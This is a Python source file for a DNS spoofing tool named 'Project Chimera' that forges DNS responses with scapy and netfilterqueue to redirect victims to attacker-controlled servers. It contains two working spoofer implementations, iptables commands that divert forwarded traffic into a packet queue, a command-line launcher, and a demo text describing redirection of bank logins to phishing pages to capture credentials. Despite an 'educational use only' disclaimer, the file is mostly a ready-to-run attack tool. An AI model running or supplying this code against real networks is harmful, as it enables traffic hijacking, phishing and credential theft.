"""
Project Chimera - DNS Spoofing Module
======================================
Intercepts DNS queries and returns fake responses.
Redirects targets to attacker-controlled servers.

EDUCATIONAL USE ONLY - Only use on networks you own!
"""

import scapy.all as scapy
from scapy.layers.dns import DNS, DNSQR, DNSRR
import argparse
import threading
import netfilterqueue  # Linux only, use Npcap on Windows

# ==================== DNS SPOOFER ====================
class DNSSpoofer:
    """
    DNS Spoofing Attack
    
    How it works:
    1. Intercept DNS queries from victim
    2. Check if query matches our target domains
    3. If match: Return fake IP (our server)
    4. If no match: Forward to real DNS
    """
    
    def __init__(self, spoofed_domains):
        """
        Args:
            spoofed_domains: Dict of {domain: fake_ip}
                Example: {'example.com': '192.168.1.50'}
        """
        self.spoofed_domains = spoofed_domains
        self.packet_count = 0
        self.spoofed_count = 0
        self.running = False
    
    def process_packet(self, packet):
        """Process intercepted packets via netfilterqueue"""
        scapy_packet = scapy.IP(packet.get_payload())
        
        if scapy_packet.haslayer(DNSQR):
            qname = scapy_packet[DNSQR].qname.decode().rstrip('.')
            
            if qname in self.spoofed_domains:
                fake_ip = self.spoofed_domains[qname]
                print(f"[!] Spoofing {qname} -> {fake_ip}")
                self.spoofed_count += 1
                
                # Create spoofed response
                spoofed_response = self.create_dns_response(scapy_packet, fake_ip)
                packet.set_payload(bytes(spoofed_response))
        
        self.packet_count += 1
        packet.accept()
    
    def create_dns_response(self, original_packet, fake_ip):
        """Create a DNS response with fake IP"""
        # Build response
        response = scapy.IP(
            dst=original_packet[scapy.IP].src,
            src=original_packet[scapy.IP].dst
        ) / scapy.UDP(
            dport=original_packet[scapy.UDP].sport,
            sport=original_packet[scapy.UDP].dport
        ) / DNS(
            id=original_packet[DNS].id,
            qr=1,  # Response
            aa=1,  # Authoritative
            qd=original_packet[DNS].qd,
            an=DNSRR(
                rrname=original_packet[DNSQR].qname,
                ttl=300,
                rdata=fake_ip
            )
        )
        
        # Fix checksums
        del response[scapy.IP].len
        del response[scapy.IP].chksum
        del response[scapy.UDP].len
        del response[scapy.UDP].chksum
        
        return response
    
    def setup_iptables(self):
        """Setup iptables to redirect DNS to NFQUEUE"""
        import os
        os.system("iptables -I FORWARD -j NFQUEUE --queue-num 0")
        print("[+] iptables rule added")
    
    def cleanup_iptables(self):
        """Remove iptables rules"""
        import os
        os.system("iptables -D FORWARD -j NFQUEUE --queue-num 0")
        print("[+] iptables rule removed")
    
    def start(self):
        """Start DNS spoofing"""
        print("=" * 60)
        print("  PROJECT CHIMERA - DNS Spoofing")
        print("=" * 60)
        print("\n[*] Spoofed Domains:")
        for domain, ip in self.spoofed_domains.items():
            print(f"    {domain} -> {ip}")
        print("\n[*] Press Ctrl+C to stop\n")
        
        self.setup_iptables()
        self.running = True
        
        try:
            queue = netfilterqueue.NetfilterQueue()
            queue.bind(0, self.process_packet)
            queue.run()
        except KeyboardInterrupt:
            pass
        finally:
            self.cleanup_iptables()
            self.print_summary()
    
    def print_summary(self):
        """Print attack summary"""
        print("\n" + "=" * 60)
        print("  DNS SPOOFING SUMMARY")
        print("=" * 60)
        print(f"\n[*] Total packets: {self.packet_count}")
        print(f"[*] Spoofed responses: {self.spoofed_count}")


# ==================== SCAPY-ONLY VERSION (Cross-platform) ====================
class DNSSpoofScapy:
    """
    DNS Spoofing using only Scapy (no netfilterqueue).
    Works on Windows/Mac but requires being on the same network.
    """
    
    def __init__(self, interface, spoofed_domains):
        self.interface = interface
        self.spoofed_domains = spoofed_domains
        self.spoofed_count = 0
    
    def process_packet(self, packet):
        """Process DNS queries"""
        if packet.haslayer(DNS) and packet[DNS].qr == 0:  # Query
            qname = packet[DNSQR].qname.decode().rstrip('.')
            
            if qname in self.spoofed_domains:
                fake_ip = self.spoofed_domains[qname]
                self.send_fake_response(packet, fake_ip)
                self.spoofed_count += 1
                print(f"[!] Spoofed: {qname} -> {fake_ip}")
    
    def send_fake_response(self, query_packet, fake_ip):
        """Send fake DNS response"""
        response = scapy.IP(
            dst=query_packet[scapy.IP].src,
            src=query_packet[scapy.IP].dst
        ) / scapy.UDP(
            dport=query_packet[scapy.UDP].sport,
            sport=53
        ) / DNS(
            id=query_packet[DNS].id,
            qr=1,
            aa=1,
            qd=query_packet[DNS].qd,
            an=DNSRR(
                rrname=query_packet[DNSQR].qname,
                ttl=300,
                rdata=fake_ip
            )
        )
        scapy.send(response, verbose=False)
    
    def start(self):
        """Start sniffing and spoofing"""
        print("[*] DNS Spoofing (Scapy mode) started...")
        try:
            scapy.sniff(
                iface=self.interface,
                filter="udp port 53",
                prn=self.process_packet,
                store=False
            )
        except KeyboardInterrupt:
            print(f"\n[*] Spoofed {self.spoofed_count} DNS responses")


# ==================== DEMO ====================
def demo_mode():
    """Demonstrate without actual attack"""
    print("=" * 60)
    print("  PROJECT CHIMERA - DNS Spoofing (DEMO MODE)")
    print("=" * 60)
    print("\n[*] This demonstrates DNS redirection attack.")
    print("[*] No actual attack is performed.\n")
    
    print("Attack Flow:")
    print("  1. Victim queries: 'What is the IP of bank.com?'")
    print("  2. Real DNS would return: 1.2.3.4 (bank's server)")
    print("  3. WE intercept and return: 192.168.1.50 (our phishing page)")
    print("  4. Victim's browser connects to our fake bank page")
    print()
    print("Common Uses:")
    print("  - Redirect to phishing pages")
    print("  - Capture credentials")
    print("  - Block access to security sites")
    print()
    print("Configuration Example:")
    print('  spoofed = {')
    print('      "bank.example.com": "192.168.1.50",')
    print('      "login.target.com": "192.168.1.50"')
    print('  }')


# ==================== MAIN ====================
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="DNS Spoofer")
    parser.add_argument("-d", "--domain", help="Domain to spoof")
    parser.add_argument("-i", "--ip", help="IP to redirect to")
    parser.add_argument("--interface", help="Network interface")
    parser.add_argument("--demo", action="store_true", help="Demo mode")
    args = parser.parse_args()
    
    if args.demo or not (args.domain and args.ip):
        demo_mode()
    else:
        spoofed_domains = {args.domain: args.ip}
        spoofer = DNSSpoofScapy(args.interface, spoofed_domains)
        spoofer.start()
